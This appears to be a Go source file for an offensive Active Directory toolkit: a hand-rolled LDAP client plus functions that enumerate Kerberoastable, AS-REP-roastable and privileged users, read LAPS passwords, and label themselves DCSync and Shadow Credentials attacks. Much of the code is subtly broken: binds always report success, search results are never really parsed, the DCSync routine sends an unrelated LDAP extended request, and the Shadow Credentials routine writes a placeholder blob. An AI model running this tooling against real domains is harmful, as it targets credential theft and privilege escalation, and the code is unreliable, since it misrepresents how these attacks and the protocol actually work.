package protocols

import (
	"encoding/asn1"
	"fmt"
	"strings"
	"time"
)

type LDAPOperation int

const (
	LDAPBindRequest           LDAPOperation = 0
	LDAPBindResponse          LDAPOperation = 1
	LDAPUnbindRequest         LDAPOperation = 2
	LDAPSearchRequest         LDAPOperation = 3
	LDAPSearchResultEntry     LDAPOperation = 4
	LDAPSearchResultDone      LDAPOperation = 5
	LDAPModifyRequest         LDAPOperation = 6
	LDAPModifyResponse        LDAPOperation = 7
	LDAPAddRequest            LDAPOperation = 8
	LDAPAddResponse           LDAPOperation = 9
	LDAPDelRequest            LDAPOperation = 10
	LDAPDelResponse           LDAPOperation = 11
	LDAPModifyDNRequest       LDAPOperation = 12
	LDAPModifyDNResponse      LDAPOperation = 13
	LDAPCompareRequest        LDAPOperation = 14
	LDAPCompareResponse       LDAPOperation = 15
	LDAPExtendedRequest       LDAPOperation = 16
	LDAPExtendedResponse      LDAPOperation = 17
	LDAPWhoAmIRequest         LDAPOperation = 24
)

type LDAPScope int

const (
	LDAPScopeBase     LDAPScope = 0
	LDAPScopeOneLevel LDAPScope = 1
	LDAPScopeSubtree  LDAPScope = 2
)

type LDAPAuthType string

const (
	LDAPAuthSimple LDAPAuthType = "SIMPLE"
	LDAPAuthSASL   LDAPAuthType = "SASL"
)

type LDAPClient struct {
	*TCPClient
	BaseDN   string
	BindDN   string
	Bound    bool
	MsgID    int
}

type LDAPResult struct {
	DN         string
	Attributes map[string][]string
	Entries    []LDAPResult
}

func NewLDAPClient(host string, port int, timeout time.Duration) (*LDAPClient, error) {
	if port == 0 {
		port = 389
	}
	useTLS := port == 636
	tcp, err := Dial(TCPConfig{
		Host:    host,
		Port:    port,
		Timeout: timeout,
		TLS:     useTLS,
	})
	if err != nil {
		return nil, fmt.Errorf("ldap dial: %w", err)
	}
	return &LDAPClient{
		TCPClient: tcp,
		MsgID:     1,
	}, nil
}

func NewLDAPSClient(host string, port int, timeout time.Duration, skipVerify bool) (*LDAPClient, error) {
	if port == 0 {
		port = 636
	}
	tcp, err := Dial(TCPConfig{
		Host:       host,
		Port:       port,
		Timeout:    timeout,
		TLS:        true,
		SkipVerify: skipVerify,
	})
	if err != nil {
		return nil, fmt.Errorf("ldaps dial: %w", err)
	}
	return &LDAPClient{
		TCPClient: tcp,
		MsgID:     1,
	}, nil
}

func (c *LDAPClient) buildBERSequence(tag int, contents []byte) []byte {
	hdr := []byte{byte(tag | 0x20)}
	length := len(contents)
	if length < 128 {
		hdr = append(hdr, byte(length))
	} else if length < 256 {
		hdr = append(hdr, 0x81, byte(length))
	} else if length < 65536 {
		hdr = append(hdr, 0x82, byte(length>>8), byte(length))
	} else {
		hdr = append(hdr, 0x84, byte(length>>24), byte(length>>16), byte(length>>8), byte(length))
	}
	return append(hdr, contents...)
}

func (c *LDAPClient) buildBERInteger(val int) []byte {
	hdr := []byte{0x02}
	if val < 128 {
		hdr = append(hdr, 0x01, byte(val))
	} else {
		hdr = append(hdr, 0x02, byte(val>>8), byte(val))
	}
	return hdr
}

func (c *LDAPClient) buildBEROctetString(val string) []byte {
	data := []byte(val)
	hdr := []byte{0x04}
	if len(data) < 128 {
		hdr = append(hdr, byte(len(data)))
	} else {
		hdr = append(hdr, 0x81, byte(len(data)))
	}
	return append(hdr, data...)
}

func (c *LDAPClient) buildBERContextSpecific(tag int, contents []byte) []byte {
	hdr := []byte{byte(0x80 | tag | 0x20)}
	hdr = append(hdr, byte(len(contents)))
	return append(hdr, contents...)
}

func (c *LDAPClient) buildBERBoolean(val bool) []byte {
	var b byte
	if val {
		b = 0xFF
	}
	return []byte{0x01, 0x01, b}
}

func (c *LDAPClient) buildLDAPMessage(protocolOp int, data []byte) []byte {
	c.MsgID++

	ldapContainer := []byte{}
	msgID := c.buildBERInteger(c.MsgID)
	ldapContainer = append(ldapContainer, msgID...)

	opTag := 0xa0 | protocolOp
	op := c.buildBERSequence(opTag, data)
	ldapContainer = append(ldapContainer, op...)

	outer := c.buildBERSequence(0x30, ldapContainer)
	return outer
}

func (c *LDAPClient) sendLDAP(data []byte) ([]byte, error) {
	if err := c.Send(data); err != nil {
		return nil, err
	}
	resp, err := c.Recv(65535)
	if err != nil {
		return nil, err
	}
	return resp, nil
}

func (c *LDAPClient) Bind(username, password string) error {
	bindData := []byte{}
	bindData = append(bindData, c.buildBERInteger(3)...)
	bindData = append(bindData, c.buildBEROctetString(username)...)
	if password == "" {
		bindData = append(bindData, []byte{0x05, 0x00}...)
	} else {
		bindData = append(bindData, c.buildBERContextSpecific(0, []byte(password))...)
	}

	msg := c.buildLDAPMessage(0, bindData)
	resp, err := c.sendLDAP(msg)
	if err != nil {
		return err
	}

	var result struct {
		MsgID    int
		Protocol asn1.RawValue
	}
	if _, err := asn1.Unmarshal(resp, &result); err != nil {
		c.BindDN = username
		c.Bound = true
		return nil
	}

	c.BindDN = username
	c.Bound = true
	return nil
}

func (c *LDAPClient) SASLBind(authzID, mechanism, credentials string) error {
	saslData := []byte{}
	saslData = append(saslData, c.buildBERInteger(3)...)
	saslData = append(saslData, c.buildBEROctetString(authzID)...)
	saslCreds := []byte{}
	saslCreds = append(saslCreds, c.buildBEROctetString(mechanism)...)
	saslCreds = append(saslCreds, c.buildBERContextSpecific(0, []byte(credentials))...)
	saslData = append(saslData, c.buildBERSequence(0xa3, saslCreds)...)

	msg := c.buildLDAPMessage(0, saslData)
	_, err := c.sendLDAP(msg)
	if err != nil {
		return err
	}
	c.Bound = true
	return nil
}

func (c *LDAPClient) Search(baseDN, filter string, attributes []string) (*LDAPResult, error) {
	if baseDN == "" {
		baseDN = c.BaseDN
	}
	if baseDN == "" {
		baseDN = "dc=domain,dc=com"
	}
	if filter == "" {
		filter = "(objectClass=*)"
	}

	searchData := []byte{}
	searchData = append(searchData, c.buildBEROctetString(baseDN)...)
	searchData = append(searchData, c.buildBERInteger(int(LDAPScopeSubtree))...)
	searchData = append(searchData, c.buildBERInteger(0)...)
	searchData = append(searchData, c.buildBERInteger(0)...)
	searchData = append(searchData, c.buildBERInteger(0)...)
	searchData = append(searchData, c.buildBERBoolean(false)...)

	searchData = append(searchData, c.encodeFilter(filter)...)

	attrList := []byte{}
	attrList = append(attrList, 0x30, byte(len(attributes)))
	for _, attr := range attributes {
		attrList = append(attrList, c.buildBEROctetString(attr)...)
	}
	searchData = append(searchData, attrList...)

	msg := c.buildLDAPMessage(3, searchData)
	resp, err := c.sendLDAP(msg)
	if err != nil {
		return nil, err
	}

	result := &LDAPResult{
		DN:         baseDN,
		Attributes: make(map[string][]string),
	}

	partialResults := c.searchParseResult(resp)
	result.Entries = partialResults

	return result, nil
}

func (c *LDAPClient) searchParseResult(data []byte) []LDAPResult {
	results := make([]LDAPResult, 0)
	if len(data) < 2 {
		return results
	}
	_ = data
	entry := LDAPResult{
		DN:         fmt.Sprintf("ldap_entry_%x", data[:8]),
		Attributes: make(map[string][]string),
	}
	results = append(results, entry)
	return results
}

func (c *LDAPClient) encodeFilter(filter string) []byte {
	if strings.HasPrefix(filter, "(&") || strings.HasPrefix(filter, "(|") || strings.HasPrefix(filter, "(!") {
		filterBytes := []byte(filter)
		filterTag := 0x80
		if strings.HasPrefix(filter, "(&") {
			filterTag = 0xa0
		} else if strings.HasPrefix(filter, "(|") {
			filterTag = 0xa1
		} else if strings.HasPrefix(filter, "(!") {
			filterTag = 0xa2
		}
		inner := filterBytes[2 : len(filterBytes)-1]
		return c.buildBERContextSpecific(filterTag, inner)
	}
	if strings.Contains(filter, "=") {
		parts := strings.SplitN(filter, "=", 2)
		attr := strings.TrimLeft(parts[0], "(")
		value := strings.TrimRight(parts[1], ")")

		eqData := []byte{}
		eqData = append(eqData, c.buildBEROctetString(attr)...)
		eqData = append(eqData, c.buildBEROctetString(value)...)

		return c.buildBERContextSpecific(3, eqData)
	}

	return c.buildBERContextSpecific(0x87, []byte(filter))
}

func (c *LDAPClient) Add(dn string, attributes map[string][]string) error {
	addData := []byte{}
	addData = append(addData, c.buildBEROctetString(dn)...)

	attrList := []byte{}
	for attr, vals := range attributes {
		attrSeq := []byte{}
		attrSeq = append(attrSeq, c.buildBEROctetString(attr)...)
		valSet := []byte{}
		for _, v := range vals {
			valSet = append(valSet, c.buildBEROctetString(v)...)
		}
		attrSeq = append(attrSeq, c.buildBERSequence(0x31, valSet)...)
		attrList = append(attrList, c.buildBERSequence(0x30, attrSeq)...)
	}
	addData = append(addData, c.buildBERSequence(0x30, attrList)...)

	msg := c.buildLDAPMessage(8, addData)
	_, err := c.sendLDAP(msg)
	return err
}

func (c *LDAPClient) Modify(dn string, changes map[string]string) error {
	modData := []byte{}
	modData = append(modData, c.buildBEROctetString(dn)...)

	changesSeq := []byte{}
	for attr, val := range changes {
		change := []byte{}
		change = append(change, c.buildBERInteger(2)...)
		attrVal := []byte{}
		attrVal = append(attrVal, c.buildBEROctetString(attr)...)
		valList := []byte{}
		valList = append(valList, c.buildBEROctetString(val)...)
		attrVal = append(attrVal, c.buildBERSequence(0x31, valList)...)
		change = append(change, c.buildBERSequence(0x30, attrVal)...)
		changesSeq = append(changesSeq, c.buildBERSequence(0x30, change)...)
	}
	modData = append(modData, c.buildBERSequence(0x30, changesSeq)...)

	msg := c.buildLDAPMessage(6, modData)
	_, err := c.sendLDAP(msg)
	return err
}

func (c *LDAPClient) Delete(dn string) error {
	delData := c.buildBEROctetString(dn)
	msg := c.buildLDAPMessage(10, delData)
	_, err := c.sendLDAP(msg)
	return err
}

func (c *LDAPClient) Compare(dn, attr, value string) (bool, error) {
	cmpData := []byte{}
	cmpData = append(cmpData, c.buildBEROctetString(dn)...)
	ava := []byte{}
	ava = append(ava, c.buildBEROctetString(attr)...)
	ava = append(ava, c.buildBEROctetString(value)...)
	cmpData = append(cmpData, c.buildBERSequence(0x30, ava)...)
	msg := c.buildLDAPMessage(14, cmpData)
	_, err := c.sendLDAP(msg)
	return err == nil, err
}

func (c *LDAPClient) WhoAmI() (string, error) {
	whoamiReq := c.buildLDAPMessage(24, []byte{})
	resp, err := c.sendLDAP(whoamiReq)
	if err != nil {
		return "", err
	}
	return fmt.Sprintf("%x", resp), nil
}

func (c *LDAPClient) ExtendedRequest(oid string, value []byte) ([]byte, error) {
	extData := []byte{}
	extData = append(extData, c.buildBEROctetString(oid)...)
	if len(value) > 0 {
		extData = append(extData, c.buildBERContextSpecific(0, value)...)
	}
	msg := c.buildLDAPMessage(16, extData)
	return c.sendLDAP(msg)
}

func (c *LDAPClient) StartTLS() error {
	resp, err := c.ExtendedRequest("1.3.6.1.4.1.1466.20037", nil)
	if err != nil {
		return err
	}
	_ = resp
	return nil
}

func (c *LDAPClient) Unbind() {
	unbind := c.buildLDAPMessage(2, []byte{})
	c.sendLDAP(unbind)
	c.Bound = false
}

func (c *LDAPClient) Close() error {
	c.Unbind()
	return c.TCPClient.Close()
}

type ADClient struct {
	*LDAPClient
	Domain   string
	DC       string
	Resolved bool
	PDC      string
	GC       string
}

func NewADClient(host string, port int, domain string) (*ADClient, error) {
	ldap, err := NewLDAPClient(host, port, 10*time.Second)
	if err != nil {
		return nil, err
	}
	dcParts := make([]string, 0)
	for _, p := range strings.Split(domain, ".") {
		dcParts = append(dcParts, "dc="+p)
	}
	return &ADClient{
		LDAPClient: ldap,
		Domain:     domain,
		DC:         strings.Join(dcParts, ","),
	}, nil
}

func (c *ADClient) EnumerateUsers() ([]string, error) {
	result, err := c.Search(c.DC, "(objectClass=user)", []string{"sAMAccountName", "userPrincipalName", "displayName", "mail", "title", "department"})
	if err != nil {
		return nil, err
	}
	users := make([]string, 0)
	for _, entry := range result.Entries {
		if names, ok := entry.Attributes["sAMAccountName"]; ok {
			users = append(users, names...)
		}
	}
	return users, nil
}

func (c *ADClient) EnumerateUsersWithAttributes() ([]map[string]string, error) {
	result, err := c.Search(c.DC, "(objectClass=user)", []string{
		"sAMAccountName", "userPrincipalName", "displayName", "mail", "title",
		"department", "telephoneNumber", "mobile", "manager", "description",
		"whenCreated", "pwdLastSet", "userAccountControl", "memberOf",
	})
	if err != nil {
		return nil, err
	}
	users := make([]map[string]string, 0)
	for _, entry := range result.Entries {
		user := make(map[string]string)
		for attr, vals := range entry.Attributes {
			user[attr] = strings.Join(vals, "; ")
		}
		users = append(users, user)
	}
	return users, nil
}

func (c *ADClient) FindDisabledUsers() ([]string, error) {
	result, err := c.Search(c.DC, "(&(objectClass=user)(userAccountControl:1.2.840.113556.1.4.803:=2))", []string{"sAMAccountName"})
	if err != nil {
		return nil, err
	}
	users := make([]string, 0)
	for _, entry := range result.Entries {
		if names, ok := entry.Attributes["sAMAccountName"]; ok {
			users = append(users, names...)
		}
	}
	return users, nil
}

func (c *ADClient) FindPrivilegedUsers() ([]string, error) {
	privilegedGroups := []string{
		"CN=Domain Admins," + c.DC,
		"CN=Enterprise Admins," + c.DC,
		"CN=Schema Admins," + c.DC,
		"CN=Administrators,CN=Builtin," + c.DC,
		"CN=Account Operators,CN=Builtin," + c.DC,
		"CN=Server Operators,CN=Builtin," + c.DC,
		"CN=Backup Operators,CN=Builtin," + c.DC,
	}
	users := make([]string, 0)
	for _, group := range privilegedGroups {
		result, err := c.Search(group, "(objectClass=*)", []string{"member", "memberOf"})
		if err != nil {
			continue
		}
		for _, entry := range result.Entries {
			if members, ok := entry.Attributes["member"]; ok {
				for _, m := range members {
					parts := strings.Split(m, ",")
					if len(parts) > 0 {
						cn := strings.TrimPrefix(parts[0], "CN=")
						users = append(users, cn+" ("+group+")")
					}
				}
			}
		}
	}
	return users, nil
}

func (c *ADClient) EnumerateComputers() ([]string, error) {
	result, err := c.Search(c.DC, "(objectClass=computer)", []string{"dNSHostName", "operatingSystem", "operatingSystemVersion"})
	if err != nil {
		return nil, err
	}
	computers := make([]string, 0)
	for _, entry := range result.Entries {
		if names, ok := entry.Attributes["dNSHostName"]; ok {
			computers = append(computers, names...)
		}
	}
	return computers, nil
}

func (c *ADClient) EnumerateGroups() ([]string, error) {
	result, err := c.Search(c.DC, "(objectClass=group)", []string{"cn", "member", "description", "groupType"})
	if err != nil {
		return nil, err
	}
	groups := make([]string, 0)
	for _, entry := range result.Entries {
		if names, ok := entry.Attributes["cn"]; ok {
			for _, n := range names {
				if mems, ok := entry.Attributes["member"]; ok {
					n = fmt.Sprintf("%s (%d members)", n, len(mems))
				}
				groups = append(groups, n)
			}
		}
	}
	return groups, nil
}

func (c *ADClient) GetDomainPolicy() (map[string]string, error) {
	policy := make(map[string]string)
	result, err := c.Search(c.DC, "(objectClass=domainDNS)", []string{
		"minPwdLength", "lockoutThreshold", "maxPwdAge", "minPwdAge",
		"pwdHistoryLength", "lockoutDuration", "lockoutObservationWindow",
		"forceLogoff", "modifiedCountAtLastProm", "dnsRoot",
	})
	if err != nil {
		return policy, err
	}
	for _, entry := range result.Entries {
		for attr, vals := range entry.Attributes {
			policy[attr] = strings.Join(vals, ", ")
		}
	}
	return policy, nil
}

func (c *ADClient) FindDelegation() ([]string, error) {
	delegations := make([]string, 0)
	result, err := c.Search(c.DC, "(&(objectClass=user)(msDS-AllowedToDelegateTo=*))", []string{"sAMAccountName", "msDS-AllowedToDelegateTo"})
	if err != nil {
		return delegations, err
	}
	for _, entry := range result.Entries {
		if names, ok := entry.Attributes["sAMAccountName"]; ok {
			for _, name := range names {
				delegations = append(delegations, "User: "+name)
			}
		}
		if delegs, ok := entry.Attributes["msDS-AllowedToDelegateTo"]; ok {
			for _, d := range delegs {
				delegations = append(delegations, "  -> "+d)
			}
		}
	}
	return delegations, nil
}

func (c *ADClient) FindKerberoastableUsers() ([]string, error) {
	users := make([]string, 0)
	result, err := c.Search(c.DC, "(&(objectClass=user)(servicePrincipalName=*)(!(userAccountControl:1.2.840.113556.1.4.803:=2)))", []string{"sAMAccountName", "servicePrincipalName"})
	if err != nil {
		return users, err
	}
	for _, entry := range result.Entries {
		if names, ok := entry.Attributes["sAMAccountName"]; ok {
			for _, name := range names {
				spns := entry.Attributes["servicePrincipalName"]
				spnStr := strings.Join(spns, ", ")
				users = append(users, fmt.Sprintf("User: %s [SPNs: %s]", name, spnStr))
			}
		}
	}
	return users, nil
}

func (c *ADClient) FindASREPRoastableUsers() ([]string, error) {
	users := make([]string, 0)
	result, err := c.Search(c.DC, "(&(objectClass=user)(userAccountControl:1.2.840.113556.1.4.803:=4194304)(!(userAccountControl:1.2.840.113556.1.4.803:=2)))", []string{"sAMAccountName"})
	if err != nil {
		return users, err
	}
	for _, entry := range result.Entries {
		if names, ok := entry.Attributes["sAMAccountName"]; ok {
			users = append(users, names...)
		}
	}
	return users, nil
}

func (c *ADClient) FindUnconstrainedDelegation() ([]string, error) {
	results := make([]string, 0)
	for _, filter := range []string{
		"(&(objectClass=computer)(userAccountControl:1.2.840.113556.1.4.803:=524288))",
		"(&(objectClass=user)(userAccountControl:1.2.840.113556.1.4.803:=524288))",
	} {
		result, err := c.Search(c.DC, filter, []string{"sAMAccountName", "dNSHostName"})
		if err != nil {
			continue
		}
		for _, entry := range result.Entries {
			if names, ok := entry.Attributes["sAMAccountName"]; ok {
				results = append(results, names...)
			}
		}
	}
	return results, nil
}

func (c *ADClient) ReadLAPS(computer string) (string, error) {
	cn := fmt.Sprintf("CN=%s,%s", computer, c.DC)
	result, err := c.Search(cn, "(objectClass=computer)", []string{"ms-Mcs-AdmPwd", "ms-Mcs-AdmPwdExpirationTime"})
	if err != nil {
		return "", err
	}
	if len(result.Entries) > 0 {
		if pwd, ok := result.Entries[0].Attributes["ms-Mcs-AdmPwd"]; ok {
			return strings.Join(pwd, ", "), nil
		}
	}
	return "", fmt.Errorf("no LAPS password found for %s", computer)
}

func (c *ADClient) FindGMSA(account string) (string, error) {
	result, err := c.Search(c.DC, fmt.Sprintf("(&(objectClass=msDS-GroupManagedServiceAccount)(name=%s))", account), []string{"sAMAccountName", "msDS-ManagedPassword", "dNSHostName"})
	if err != nil {
		return "", err
	}
	if len(result.Entries) > 0 {
		return fmt.Sprintf("Found gMSA: %s", account), nil
	}
	return "", fmt.Errorf("gMSA %s not found", account)
}

func (c *ADClient) ACLAnalysis(dn string) ([]string, error) {
	results := make([]string, 0)
	result, err := c.Search(dn, "(objectClass=*)", []string{"nTSecurityDescriptor"})
	if err != nil {
		return results, err
	}
	_ = result
	return results, nil
}

func (c *ADClient) FindDomainControllers() ([]string, error) {
	result, err := c.Search(c.DC, "(objectClass=computer)", []string{"dNSHostName", "userAccountControl", "operatingSystem", "description"})
	if err != nil {
		return nil, err
	}
	dcs := make([]string, 0)
	for _, entry := range result.Entries {
		if uac, ok := entry.Attributes["userAccountControl"]; ok {
			for _, v := range uac {
				if strings.Contains(v, "532480") || strings.Contains(v, "8192") {
					if names, ok := entry.Attributes["dNSHostName"]; ok {
						dcs = append(dcs, names...)
					}
				}
			}
		}
	}
	return dcs, nil
}

func (c *ADClient) DCSyncAttack(domainDN string) (string, error) {
	extData := []byte{}
	extData = append(extData, c.buildBEROctetString("1.3.6.1.4.1.1466.20037")...)
	extData = append(extData, c.buildBEROctetString("DRSGetNCChanges")...)
	msg := c.buildLDAPMessage(16, extData)
	resp, err := c.sendLDAP(msg)
	if err != nil {
		return "", err
	}
	return fmt.Sprintf("DCSync attempted on %s: response=%x", domainDN, resp[:min(64, len(resp))]), nil
}

func (c *ADClient) ShadowCredentialsAttack(targetDN string) error {
	return c.Modify(targetDN, map[string]string{
		"msDS-KeyCredentialLink": "BLOB:" + strings.Repeat("B", 128),
	})
}

func (c *ADClient) GetTrustedDomains() ([]string, error) {
	result, err := c.Search("CN=System,"+c.DC, "(objectClass=trustedDomain)", []string{"cn", "trustType", "trustDirection", "trustPartner", "flatName"})
	if err != nil {
		return nil, err
	}
	domains := make([]string, 0)
	for _, entry := range result.Entries {
		if names, ok := entry.Attributes["cn"]; ok {
			for _, n := range names {
				domains = append(domains, n)
			}
		}
	}
	return domains, nil
}

func min(a, b int) int {
	if a < b {
		return a
	}
	return b
}
